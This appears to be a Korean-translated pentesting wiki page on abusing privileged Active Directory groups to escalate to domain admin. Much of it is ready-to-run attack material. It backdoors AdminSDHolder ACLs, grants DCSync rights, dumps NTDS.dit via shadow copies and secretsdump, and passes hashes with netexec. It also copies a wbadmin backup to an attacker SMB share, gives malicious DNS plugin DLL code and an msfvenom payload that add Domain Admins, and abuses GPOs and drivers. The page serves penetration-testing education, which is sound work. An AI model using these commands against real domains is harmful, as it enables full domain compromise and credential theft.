# <span class="translation-source-anchor" id="privileged-groups"></span>권한이 있는 그룹

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="well-known-groups-with-administration-privileges"></span>관리 권한이 있는 기본 제공 그룹

- **관리자**
- **도메인 관리자**
- **엔터프라이즈 관리자**

## <span class="translation-source-anchor" id="account-operators"></span>계정 운영자

이 그룹은 도메인에서 관리자가 아닌 계정과 그룹을 만들 수 있는 권한을 부여받습니다. 또한 도메인 컨트롤러(DC)에 로컬로 로그인할 수 있습니다.

이 그룹의 구성원을 확인하려면 다음 명령을 실행합니다.

```bash
Get-NetGroupMember -Identity "Account Operators" -Recurse
```

새 사용자를 추가할 수 있으며 DC에 로컬로 로그인할 수도 있습니다.<sup>[[1]](#references)</sup>

계정 관리에서 로컬 관리자 액세스로 이어지는 조건부 경로는 **컴퓨터의 LAPS 암호를 읽도록 위임된 일반 그룹**입니다. 해당 그룹에 대한 유효한 구성원 쓰기 권한이 있는지, 그룹이 보호되는지, 새 계정이나 제어 가능한 계정이 실제로 그룹에 가입할 수 있는지 확인하세요. 대상 컴퓨터의 LAPS 읽기 권한을 테스트하기 전에 계정의 토큰을 새로 고치세요. 암호화된 Windows LAPS의 경우 디렉터리 읽기 권한과 암호 해독 권한은 별개의 요구 사항입니다. 그룹 구성원 자격이나 계정 운영자 구성원 자격만으로는 어느 쪽도 확보되지 않습니다. [Microsoft의 계정 운영자 범위](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups) 및 [Windows LAPS 위임](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory)을 참조하세요.

## <span class="translation-source-anchor" id="adminsdholder-group"></span>AdminSDHolder 그룹

**AdminSDHolder** 그룹의 액세스 제어 목록(ACL)은 Active Directory의 모든 "보호된 그룹"(높은 권한을 가진 그룹 포함)에 대한 권한을 설정하므로 매우 중요합니다. 이 메커니즘은 무단 수정을 방지하여 해당 그룹의 보안을 보장합니다.

공격자는 **AdminSDHolder** 그룹의 ACL을 수정하여 일반 사용자에게 모든 권한을 부여하는 방식으로 이를 악용할 수 있습니다. 이렇게 하면 해당 사용자는 모든 보호된 그룹을 완전히 제어할 수 있습니다. 시스템 설계상 이 사용자의 권한이 변경되거나 제거되더라도 한 시간 이내에 자동으로 복구됩니다.<sup>[[14]](#references)</sup>

최신 Windows Server 설명서에서도 몇몇 기본 제공 운영자 그룹을 **보호된** 개체로 취급합니다(`Account Operators`, `Backup Operators`, `Print Operators`, `Server Operators`, `Domain Admins`, `Enterprise Admins`, `Key Admins`, `Enterprise Key Admins` 등). **SDProp** 프로세스는 기본적으로 60분마다 **PDC 에뮬레이터**에서 실행되며, `adminCount=1`을 설정하고 보호된 개체의 상속을 비활성화합니다. 이는 지속성을 확보하는 데 유용하며, 보호된 그룹에서 제거되었지만 상속되지 않는 ACL이 여전히 남아 있는 오래된 권한 사용자를 찾아내는 데도 유용합니다.<sup>[[12]](#references)</sup>

구성원을 검토하고 권한을 수정하는 명령은 다음과 같습니다.

```bash
Get-NetGroupMember -Identity "AdminSDHolder" -Recurse
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,DC=testlab,DC=local' -PrincipalIdentity matt -Rights All
Get-ObjectAcl -SamAccountName "Domain Admins" -ResolveGUIDs | ?{$_.IdentityReference -match 'spotless'}
```

```powershell
# Hunt users/groups that still have adminCount=1
Get-ADObject -LDAPFilter '(adminCount=1)' -Properties adminCount,distinguishedName |
  Select-Object distinguishedName
```

복원 프로세스를 신속히 진행할 수 있는 스크립트가 있습니다: [Invoke-ADSDPropagation.ps1](https://github.com/edemilliere/ADSI/blob/master/Invoke-ADSDPropagation.ps1).

자세한 내용은 [ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence)을 참조하세요.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ad-recycle-bin"></span>AD 휴지통

삭제된 개체의 표시 여부는 유효한 디렉터리 권한으로 결정됩니다. 그룹 이름만으로는 현재 ID가 개체를 나열하거나 복원할 수 있음을 증명하지 않습니다. 전체 복원을 위해서는 삭제 전에 AD 휴지통이 활성화되어 있어야 합니다. 또한 복원하려면 명명 컨텍스트 루트의 Reanimate-Tombstones 권한, 이름 변경 권한, 대상 컨테이너의 CREATE_CHILD 권한이 필요합니다. [Microsoft의 휴지통 지침](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) 및 [삭제 취소 권한 부여 규칙](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004)은 이러한 조건을 구분합니다. 삭제된 개체 읽기 권한이 있는 인증된 ID는 민감한 정보를 드러낼 수 있는 레코드를 검사할 수 있습니다:

```bash
Get-ADObject -filter 'isDeleted -eq $true' -includeDeletedObjects -Properties *
```

이는 **이전 권한 경로를 복구하는** 데 유용합니다. 삭제된 개체에는 `lastKnownParent`, `memberOf`, `sIDHistory`, `adminCount`, 이전 SPN 또는 삭제된 권한 그룹의 DN이 계속 노출될 수 있으며, 이 그룹은 나중에 다른 운영자가 복원할 수 있습니다.

개체가 삭제된 상태로 남아 있는 동안 애플리케이션에서 정의한 특성에도 이전 자격 증명 자료가 남아 있을 수 있습니다. 이를 별도의 검토 단서로 취급하세요. 현재 ID는 삭제된 개체를 열거할 수 있을 뿐 아니라 **그리고** 해당 특성을 읽을 권한이 있어야 하고, 값은 실제로 사용할 수 있는 자격 증명이어야 하며, 여전히 활성 상태인 보안 주체가 이를 받아들여야 합니다. 그룹 구성원 자격이나 삭제된 계정 이름만으로는 이러한 단계 중 어느 것도 증명되지 않습니다. 일반적인 열거 과정에서 자격 증명 값을 출력하지 마세요. [Microsoft의 휴지통 설명서](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin)에서는 삭제 후 특성이 보존되는 현상을 설명합니다.

```powershell
Get-ADObject -Filter 'isDeleted -eq $true' -IncludeDeletedObjects `
  -Properties samAccountName,lastKnownParent,memberOf,sIDHistory,adminCount,servicePrincipalName |
  Select-Object samAccountName,lastKnownParent,adminCount,sIDHistory,servicePrincipalName
```

### <span class="translation-source-anchor" id="reanimating-a-deleted-account-through-delegated-acls"></span>위임된 ACL을 통한 삭제된 계정 재활성화

ACL 도구에서 삭제된 계정에 대해 `WRITE` 결과가 나오는 것은 단서일 뿐, 모든 삭제 취소 권한이 유효하다는 증거는 아닙니다.<sup>[[18]](#references)</sup> 삭제된 개체의 ACL과 `lastKnownParent`를 직접 검사하세요. BloodHound 경로에는 삭제된 개체의 ACL이 포함되지 않을 수 있습니다.<sup>[[19]](#references)</sup> 복원된 계정에는 암호 해시가 유지될 수 있지만, 계정을 복원한다고 해서 암호가 공개되거나 암호 재설정 권한이 부여되는 것은 아닙니다. 인증에는 여전히 유효한 자격 증명이 필요합니다.<sup>[[19]](#references)</sup>

Linux에서 숨겨진 삭제 계정을 열거하고 재활성화 권한을 확인하려면 재활용된 개체 및 비활성화된 링크 LDAP 컨트롤과 함께 `bloodyAD`를 사용하세요. 그런 다음 `sAMAccountName`으로 선택한 계정을 복원하세요. 예시의 도메인, 호스트 및 ID를 평가 대상 환경에 맞게 바꾸고, 쓰기 전에 대상 DN과 `lastKnownParent`를 확인하세요.<sup>[[19]](#references)</sup>

```bash
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get writable
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get object 'DC=example,DC=local' --attr nTSecurityDescriptor --resolve-sd | grep -i Reanimate-Tombstones
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get search -c 1.2.840.113556.1.4.2064 -c 1.2.840.113556.1.4.2065 --base 'CN=Deleted Objects,DC=example,DC=local' --filter '(sAMAccountName=*)' --attr sAMAccountName,lastKnownParent,objectSid
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' set restore target.user
```

### <span class="translation-source-anchor" id="domain-controller-access"></span>도메인 컨트롤러 액세스

사용자가 `Server Operators` 그룹에 속하지 않으면 DC의 파일에 대한 액세스가 제한되며, 이 그룹에 속하면 액세스 수준이 달라집니다.

### <span class="translation-source-anchor" id="privilege-escalation"></span>권한 상승

Sysinternals의 `PsService` 또는 `sc`를 사용하면 서비스 권한을 검사하고 수정할 수 있습니다. 예를 들어 `Server Operators` 그룹은 특정 서비스를 완전히 제어할 수 있으므로 임의 명령을 실행하고 권한을 상승시킬 수 있습니다:<sup>[[1]](#references)</sup>

```cmd
C:\> .\PsService.exe security AppReadiness
```

이 명령은 `Server Operators`가 모든 권한을 가지고 있어 높은 권한으로 서비스를 조작할 수 있음을 보여줍니다.

## <span class="translation-source-anchor" id="backup-operators"></span>백업 운영자

`Backup Operators` 그룹에 속해 있으면 호스트의 로컬 정책과 로그온 세션에 따라 `SeBackupPrivilege` 및 `SeRestorePrivilege` 권한이 부여될 수 있습니다. `whoami /groups` 및 `whoami /priv`를 사용하여 **명령을 실행하는 프로세스의 유효 토큰**을 확인하세요. 그룹에 속해 있다는 사실만으로 `SeBackupPrivilege`가 존재하고 활성화되어 있음을 증명할 수는 없습니다. 권한은 존재하지만 비활성화된 경우 해당 토큰에서 활성화할 수 있습니다. 권한이 없거나 제거된 경우에는 이러한 백업 작업에 사용할 수 없습니다. `SeBackupPrivilege`는 백업을 인식하는 API를 통한 보호된 **읽기**를 지원합니다(예: `FILE_FLAG_BACKUP_SEMANTICS` 또는 `robocopy /B`). `SeRestorePrivilege`는 복원/쓰기 작업을 위한 별도의 권한입니다. 일반적인 디렉터리 목록 조회 및 복사는 반드시 백업 의미 체계를 사용하는 것은 아닙니다.<sup>[[1]](#references)</sup>

그룹 구성원을 나열하려면 다음을 실행하세요:

```bash
Get-NetGroupMember -Identity "Backup Operators" -Recurse
```

### <span class="translation-source-anchor" id="local-attack"></span>로컬 공격

유효 토큰에 `SeBackupPrivilege`가 있는 호스트에서는 다음과 같이 백업을 인식하는 복사 방법으로 보호된 파일을 읽을 수 있습니다:

1. 필요한 라이브러리를 가져옵니다:

```bash
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
```

2. 권한은 존재하지만 비활성화된 경우, 이 프로세스에서 권한을 활성화하고 상태를 확인하세요:

```bash
Set-SeBackupPrivilege
Get-SeBackupPrivilege
```

3. 제한된 디렉터리에서 파일을 복사합니다. 예:

```bash
dir C:\Users\Administrator\
Copy-FileSeBackupPrivilege C:\Users\Administrator\report.pdf c:\temp\x.pdf -Overwrite
```

### <span class="translation-source-anchor" id="ad-attack"></span>AD 공격

`NTDS.dit`는 **도메인 컨트롤러(DC)** 의 Active Directory 데이터베이스입니다. 이 경로를 사용하려면 DC에서 적절한 토큰이 있어야 하며 데이터베이스가 있는 볼륨에 액세스할 수 있어야 합니다. 다른 곳에서 Backup Operators 그룹에 속해 있어도 특정 DC에 액세스할 수 있는 것은 아닙니다. 실행 중인 데이터베이스는 일반적으로 잠겨 있으므로 복사하기 전에 액세스 가능한 섀도 복사본이나 다른 백업 기능을 사용하세요. 섀도 복사본을 만들거나 노출할 수 있는지 여부는 호스트의 VSS 구성과 호출자의 권한에도 달려 있습니다. 아래 예에서는 DC가 `NTDS.dit`를 `C:` 드라이브의 `\Windows\NTDS`에 저장한다고 가정합니다. 그렇지 않으면 볼륨과 경로를 조정하세요.

#### <span class="translation-source-anchor" id="using-diskshadowexe"></span>diskshadow.exe 사용

1. 허용되는 경우 DC의 `C:` 드라이브에 섀도 복사본을 만들고 이를 `F:`로 노출합니다:

```cmd
diskshadow.exe
set verbose on
set metadata C:\Windows\Temp\meta.cab
set context clientaccessible
begin backup
add volume C: alias cdrive
create
expose %cdrive% F:
end backup
exit
```

2. 섀도 복사본에서 `NTDS.dit`를 복사합니다:

```cmd
mkdir C:\Tools
Copy-FileSeBackupPrivilege F:\Windows\NTDS\ntds.dit C:\Tools\ntds.dit
```

또는 파일 복사에 `robocopy`를 사용합니다:

```cmd
robocopy /B F:\Windows\NTDS C:\Tools ntds.dit
```

3. 오프라인 추출을 위해 DC의 `SYSTEM` 하이브를 저장합니다. `SAM`은 구성원 시스템의 로컬 계정 데이터베이스입니다. DC의 `SAM` 하이브는 `NTDS.dit`를 대체하지 않으며 도메인 Administrator 해시의 출처도 아닙니다:

```cmd
reg save HKLM\SYSTEM C:\Tools\SYSTEM.SAV
```

4. `ntds.dit`와 `SYSTEM.SAV`를 분석 호스트로 전송하고 도메인 계정 해시를 추출합니다. 구성원 시스템에서 저장한 `SAM` 하이브는 해당 시스템의 `SYSTEM` 하이브와 함께 사용하면 로컬 계정 해시를 추출할 수 있습니다:

```shell-session
secretsdump.py -ntds ntds.dit -system SYSTEM.SAV LOCAL
```

5. **도메인** 관리자 해시를 `NTDS.dit`에서 복구했다면, 이를 사용해 도메인 인증을 테스트할 수 있습니다. `SAM.SAV`에서 얻은 로컬 관리자 해시는 다른 자격 증명이므로 도메인 관리자로 인증하는 데 사용할 수 없습니다.<sup>[[11]](#references)</sup>

```bash
# Use the recovered domain Administrator NT hash to authenticate without the cleartext password
netexec winrm <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> -x "whoami"

# Or execute via SMB using an exec method
netexec smb <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> --exec-method smbexec -x cmd
```

#### <span class="translation-source-anchor" id="using-wbadminexe"></span>wbadmin.exe 사용

1. 공격자 머신에 SMB 서버용 NTFS 파일 시스템을 설정하고 대상 머신에 SMB 자격 증명을 캐시합니다.
2. 시스템 백업 및 `NTDS.dit` 추출에 `wbadmin.exe`를 사용합니다:
   ```cmd
   net use X: \\<AttackIP>\sharename /user:smbuser password
   echo "Y" | wbadmin start backup -backuptarget:\\<AttackIP>\sharename -include:c:\windows\ntds
   wbadmin get versions
   echo "Y" | wbadmin start recovery -version:<date-time> -itemtype:file -items:c:\windows\ntds\ntds.dit -recoverytarget:C:\ -notrestoreacl
   ```

실제 시연은 [IPPSEC 데모 영상](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610s)을 참조하세요.

## <span class="translation-source-anchor" id="dnsadmins"></span>DNS 관리자

**DnsAdmins** 그룹의 구성원은 권한을 악용하여 DNS 서버에서 SYSTEM 권한으로 임의의 DLL을 로드할 수 있습니다. DNS 서버는 도메인 컨트롤러에서 호스팅되는 경우가 많습니다. 이 기능은 상당한 악용 가능성을 제공합니다.

DnsAdmins 그룹의 구성원을 나열하려면 다음을 사용합니다:

```bash
Get-NetGroupMember -Identity "DnsAdmins" -Recurse
```

### <span class="translation-source-anchor" id="execute-arbitrary-dll-cve202140469"></span>임의 DLL 실행(CVE‑2021‑40469)

> [!NOTE]
> 이 취약점을 악용하면 DNS 서비스(대개 DC 내부)에서 SYSTEM 권한으로 임의 코드를 실행할 수 있습니다. 이 문제는 2021년에 수정되었습니다.

구성원은 다음과 같은 명령을 사용해 DNS 서버가 임의의 DLL을 로드하도록 할 수 있습니다(로컬 또는 원격 공유에서):

```bash
dnscmd [dc.computername] /config /serverlevelplugindll c:\path\to\DNSAdmin-DLL.dll
dnscmd [dc.computername] /config /serverlevelplugindll \\1.2.3.4\share\DNSAdmin-DLL.dll
An attacker could modify the DLL to add a user to the Domain Admins group or execute other commands with SYSTEM privileges. Example DLL modification and msfvenom usage:

# If dnscmd is not installed run from aprivileged PowerShell session:
Install-WindowsFeature -Name RSAT-DNS-Server -IncludeManagementTools
```

```c
// Modify DLL to add user
DWORD WINAPI DnsPluginInitialize(PVOID pDnsAllocateFunction, PVOID pDnsFreeFunction)
{
    system("C:\\Windows\\System32\\net.exe user Hacker T0T4llyrAndOm... /add /domain");
    system("C:\\Windows\\System32\\net.exe group \"Domain Admins\" Hacker /add /domain");
}
```

```bash
// Generate DLL with msfvenom
msfvenom -p windows/x64/exec cmd='net group "domain admins" <username> /add /domain' -f dll -o adduser.dll
```

DLL을 로드하려면 DNS 서비스를 다시 시작해야 합니다(추가 권한이 필요할 수 있음):

```csharp
sc.exe \\dc01 stop dns
sc.exe \\dc01 start dns
```

이 공격 벡터에 대한 자세한 내용은 ired.team을 참조하세요.

#### Mimilib.dll

명령 실행을 위해 mimilib.dll을 사용하는 것도 가능합니다. 특정 명령이나 리버스 셸을 실행하도록 수정하면 됩니다. 자세한 내용은 [이 게시물](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html)을 확인하세요.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="wpad-record-for-mitm"></span>MitM용 WPAD 레코드

DnsAdmins는 전역 쿼리 차단 목록을 비활성화한 후 WPAD 레코드를 생성하여 DNS 레코드를 조작하고 중간자(MitM) 공격을 수행할 수 있습니다. Responder나 Inveigh 같은 도구를 사용해 네트워크 트래픽을 스푸핑하고 캡처할 수 있습니다.

### <span class="translation-source-anchor" id="event-log-readers"></span>이벤트 로그 판독기
구성원은 이벤트 로그에 접근하여 평문 암호나 명령 실행 세부 정보 등 민감한 정보를 찾을 수 있습니다:

```bash
# Get members and search logs for sensitive information
Get-NetGroupMember -Identity "Event Log Readers" -Recurse
Get-WinEvent -LogName security | where { $_.ID -eq 4688 -and $_.Properties[8].Value -like '*/user*'}
```

## <span class="translation-source-anchor" id="exchange-windows-permissions"></span>Exchange Windows 권한

이 그룹은 도메인 개체의 DACL을 수정할 수 있으며, 이를 통해 DCSync 권한을 부여할 수도 있습니다. 이 그룹을 악용한 권한 상승 기법은 Exchange-AD-Privesc GitHub 저장소에 자세히 설명되어 있습니다.

```bash
# List members
Get-NetGroupMember -Identity "Exchange Windows Permissions" -Recurse
```

이 그룹의 구성원으로서 작업할 수 있다면, 전형적인 악용 방법은 공격자가 제어하는 보안 주체에 [DCSync](dcsync.md)에 필요한 복제 권한을 부여하는 것입니다:

```bash
Add-DomainObjectAcl -TargetIdentity "DC=testlab,DC=local" -PrincipalIdentity attacker -Rights DCSync
Get-ObjectAcl -DistinguishedName "DC=testlab,DC=local" -ResolveGUIDs | ?{$_.IdentityReference -match 'attacker'}
```

과거에는 **PrivExchange**가 사서함 접근, 강제된 Exchange 인증, LDAP 릴레이를 연계하여 이와 동일한 권한을 확보했습니다. 해당 릴레이 경로가 완화된 경우에도 `Exchange Windows Permissions`의 직접 구성원이거나 Exchange 서버를 제어하는 것은 도메인 복제 권한을 얻는 데 여전히 가치가 높은 경로입니다.

## <span class="translation-source-anchor" id="hyper-v-administrators"></span>Hyper-V 관리자

Hyper-V Administrators는 Hyper-V에 대한 전체 접근 권한을 가지므로, 이를 악용해 가상화된 도메인 컨트롤러를 제어할 수 있습니다. 여기에는 실행 중인 DC를 복제하고 NTDS.dit 파일에서 NTLM 해시를 추출하는 작업이 포함됩니다.

### <span class="translation-source-anchor" id="exploitation-example"></span>악용 사례

실질적인 악용은 대개 예전의 호스트 수준 LPE 기법이 아니라 **DC 디스크/체크포인트에 대한 오프라인 액세스**입니다. Hyper-V 호스트에 액세스할 수 있으면 운영자는 가상화된 도메인 컨트롤러의 체크포인트를 만들거나 내보내고, VHDX를 탑재한 다음, 게스트 내부의 LSASS에 접근하지 않고도 `NTDS.dit`, `SYSTEM` 및 기타 비밀 정보를 추출할 수 있습니다:

```bash
# Host-side enumeration
Get-VM
Get-VHD -VMId <vm-guid>

# After exporting or checkpointing the DC, mount the disk read-only
Mount-VHD -Path 'C:\HyperV\Virtual Hard Disks\DC01.vhdx' -ReadOnly
```

그런 다음 `Backup Operators` 워크플로를 재사용해 `Windows\NTDS\ntds.dit`와 레지스트리 하이브를 오프라인으로 복사합니다. 관련 백업 파일 워크플로:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

## <span class="translation-source-anchor" id="group-policy-creators-owners"></span>그룹 정책 작성자 소유자	

이 그룹의 구성원은 도메인에서 그룹 정책을 만들 수 있습니다. 그러나 구성원은 사용자나 그룹에 그룹 정책을 적용하거나 기존 GPO를 편집할 수 없습니다.

중요한 점은 **새 GPO의 소유자가 작성자가 된다**는 것이며, 보통 이후에 이를 편집할 수 있는 충분한 권한도 얻습니다. 따라서 다음 중 하나가 가능할 때 이 그룹이 주목할 만합니다:

- 악성 GPO를 만들고 관리자에게 대상 OU/도메인에 연결하도록 설득
- 이미 유용한 위치에 연결된, 자신이 만든 GPO 편집
- GPO 연결을 허용하는 다른 위임 권한을 악용하고, 이 그룹으로 편집 권한 확보

실질적인 악용은 일반적으로 SYSVOL에 저장된 정책 파일을 통해 **즉시 작업**, **시작 스크립트**, **로컬 관리자 구성원 자격** 또는 **사용자 권한 할당**을 변경하는 것을 의미합니다.<sup>[[3]](#references)[[4]](#references)[[13]](#references)[[16]](#references)</sup>

```bash
# Example with SharpGPOAbuse: add an immediate task that executes as SYSTEM
SharpGPOAbuse.exe --AddImmediateTask --TaskName "HT-Task" --Author TESTLAB\\Administrator --Command "cmd.exe" --Arguments "/c whoami > C:\\Windows\\Temp\\gpo.txt" --GPOName "Security Update"
```

`SYSVOL`을 통해 GPO를 수동으로 편집하는 경우, 변경만으로는 충분하지 않다는 점에 유의하세요. `versionNumber`, `GPT.ini`, 때로는 `gPCMachineExtensionNames`도 업데이트해야 합니다. 그렇지 않으면 클라이언트가 정책 새로 고침을 무시합니다.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="organization-management"></span>조직 관리

**Microsoft Exchange**가 배포된 환경에는 **조직 관리**라는 특수 그룹이 있으며, 상당한 권한을 보유합니다. 이 그룹에는 **모든 도메인 사용자의 사서함에 액세스할** 권한이 있으며, 'Microsoft Exchange Security Groups' 조직 구성 단위(OU)에 대해 **모든 권한**을 보유합니다. 이 제어 권한에는 권한 상승에 악용될 수 있는 **`Exchange Windows Permissions`** 그룹이 포함됩니다.

### <span class="translation-source-anchor" id="privilege-exploitation-and-commands"></span>권한 악용 및 명령

#### <span class="translation-source-anchor" id="print-operators"></span>인쇄 운영자

**인쇄 운영자** 그룹의 구성원은 **`SeLoadDriverPrivilege`** 를 비롯한 여러 권한을 부여받습니다. 이를 통해 **도메인 컨트롤러에 로컬로 로그온**하고, 도메인 컨트롤러를 종료하며, 프린터를 관리할 수 있습니다. 이 권한을 악용하려면, 특히 권한이 낮은 컨텍스트에서 **`SeLoadDriverPrivilege`** 가 표시되지 않는 경우 UAC(사용자 계정 컨트롤)를 우회해야 합니다.<sup>[[1]](#references)</sup>

이 그룹의 구성원을 나열하려면 다음 PowerShell 명령을 사용합니다:

```bash
Get-NetGroupMember -Identity "Print Operators" -Recurse
```

도메인 컨트롤러에서는 기본 도메인 컨트롤러 정책이 `Print Operators`에 **`SeLoadDriverPrivilege`** 를 부여하므로 이 그룹은 위험합니다. 이 그룹 구성원의 상승된 토큰을 얻으면 권한을 활성화하고 서명되었지만 취약한 드라이버를 로드해 커널/SYSTEM으로 이동할 수 있습니다.<sup>[[2]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)[[17]](#references)</sup> 토큰 처리에 대한 자세한 내용은 [액세스 토큰](../windows-local-privilege-escalation/access-tokens.md)을 참조하세요.

#### <span class="translation-source-anchor" id="remote-desktop-users"></span>원격 데스크톱 사용자

이 그룹의 구성원은 원격 데스크톱 프로토콜(RDP)을 통해 PC에 액세스할 수 있습니다. PowerShell 명령을 사용하여 구성원을 열거할 수 있습니다.

```bash
Get-NetGroupMember -Identity "Remote Desktop Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Desktop Users"
```

RDP 악용에 관한 자세한 내용은 전용 침투 테스트 자료에서 확인할 수 있습니다.

#### <span class="translation-source-anchor" id="remote-management-users"></span>원격 관리 사용자

구성원은 **Windows 원격 관리(WinRM)** 을 통해 PC에 액세스할 수 있습니다. 다음을 사용하여 구성원을 열거할 수 있습니다.

```bash
Get-NetGroupMember -Identity "Remote Management Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Management Users"
```

**WinRM** 관련 악용 기법은 관련 문서를 참조하세요.

#### <span class="translation-source-anchor" id="server-operators"></span>서버 운영자

이 그룹에는 도메인 컨트롤러에서 백업 및 복원 권한, 시스템 시간 변경, 시스템 종료 등 다양한 구성을 수행할 권한이 있습니다.<sup>[[1]](#references)</sup> 구성원을 열거하는 명령은 다음과 같습니다.

```bash
Get-NetGroupMember -Identity "Server Operators" -Recurse
```

도메인 컨트롤러에서 `Server Operators` 그룹은 일반적으로 **서비스를 재구성하거나 시작/중지**할 수 있는 충분한 권한을 상속하며, 기본 DC 정책에 따라 `SeBackupPrivilege`/`SeRestorePrivilege` 권한도 부여받습니다. 실제로 이 그룹은 **서비스 제어 악용**과 **NTDS 추출**을 잇는 다리 역할을 합니다.

```cmd
sc.exe \\dc01 query
sc.exe \\dc01 qc <service>
.\PsService.exe security <service>
```

서비스 목록을 표시할 수 없다고 해서 **알려진 서비스**에 대한 액세스까지 불가능한 것은 아닙니다. 서비스 제어 관리자는 서비스 목록 표시 권한인 `SC_MANAGER_ENUMERATE_SERVICE`와 별도로 `SC_MANAGER_CONNECT`를 확인합니다. 이름이 지정된 서비스를 열 때는 `SERVICE_CHANGE_CONFIG` 및 `SERVICE_START`를 비롯한 해당 서비스 자체의 권한을 확인합니다. 일반적인 `sc.exe query` 명령이 실패하더라도 유효 토큰과 해당 서비스의 ACL을 검토하세요. 구성 권한만으로는 충분하지 않습니다. 더 높은 권한으로 전환할 수 있는지는 서비스 계정, 시작/중지 권한, 사용 가능한 트리거에 따라 달라집니다. [Microsoft 서비스 액세스 권한 참조](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights)를 확인하세요.

서비스 ACL에서 이 그룹에 변경/시작 권한을 부여한다면, 서비스를 임의의 명령을 가리키도록 설정하고 `LocalSystem`으로 시작한 다음 원래 `binPath`를 복원하세요. 서비스 제어가 제한되어 있다면 위의 `Backup Operators` 기법을 사용해 `NTDS.dit`를 복사하세요.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [ired.team – 권한 있는 계정 및 토큰 권한](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [2] [Tarlogic – 권한 상승을 위한 SeLoadDriverPrivilege 악용](https://www.tarlogic.com/en/blog/abusing-seloaddriverprivilege-for-privilege-escalation/)
- [3] [harmj0y – GPO 권한 악용](https://blog.harmj0y.net/redteaming/abusing-gpo-permissions/)
- [4] [rastamouse – GPO 악용 1부(Internet Archive)](https://web.archive.org/web/20190416075109/https://rastamouse.me/2019/01/gpo-abuse-part-1/)
- [5] [killswitch-GUI – HotLoad-Driver(ntloaddriver.cpp)](https://github.com/killswitch-GUI/HotLoad-Driver/blob/master/NtLoadDriver/EXE/NtLoadDriver-C%2B%2B/ntloaddriver.cpp#L13)
- [6] [tandasat – ExploitCapcom](https://github.com/tandasat/ExploitCapcom)
- [7] [TarlogicSecurity – EoPLoadDriver(eoploaddriver.cpp)](https://github.com/TarlogicSecurity/EoPLoadDriver/blob/master/eoploaddriver.cpp)
- [8] [FuzzySecurity – Capcom-Rootkit(Capcom.sys)](https://github.com/FuzzySecurity/Capcom-Rootkit/blob/master/Driver/Capcom.sys)
- [9] [SpecterOps – GPO 및 OU에 대한 레드팀 가이드](https://posts.specterops.io/a-red-teamers-guide-to-gpos-and-ous-f0d03976a31e)
- [10] [Microsoft Learn – ZwLoadDriver 함수](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-zwloaddriver)
- [11] [HTB: Baby — 익명 LDAP → 비밀번호 스프레이 → SeBackupPrivilege → 도메인 관리자](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)
- [12] [Microsoft Learn – 부록 C: Active Directory의 보호된 계정 및 그룹](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/appendix-c--protected-accounts-and-groups-in-active-directory)
- [13] [WithSecure 연구소 – SharpGPOAbuse](https://labs.withsecure.com/tools/sharpgpoabuse)
- [14] [ired.team – 도메인 관리자 지속성을 얻기 위해 AdminSDHolder를 악용하고 백도어를 설치하는 방법](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence)
- [15] [Lab of a Penetration Tester – Active Directory에서 권한 상승을 위해 DnsAdmins 권한 악용하기](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html)
- [16] [BloodHound – GenericAll 엣지 악용 정보](https://bloodhound.specterops.io/resources/edges/generic-all)
- [17] [Undocumented NT Internals – NtLoadDriver 함수 (Internet Archive)](https://web.archive.org/web/20200313000124/http://undocumented.ntinternals.net/index.html?page=UserMode%2FUndocumented%20Functions%2FExecutable%20Images%2FNtLoadDriver.html)
- [18] [MS-ADTS - 삭제 취소 권한 부여 규칙](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004)
- [19] [0xdf - HTB: 체크포인트](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)

{{#include ../../banners/hacktricks-training.md}}
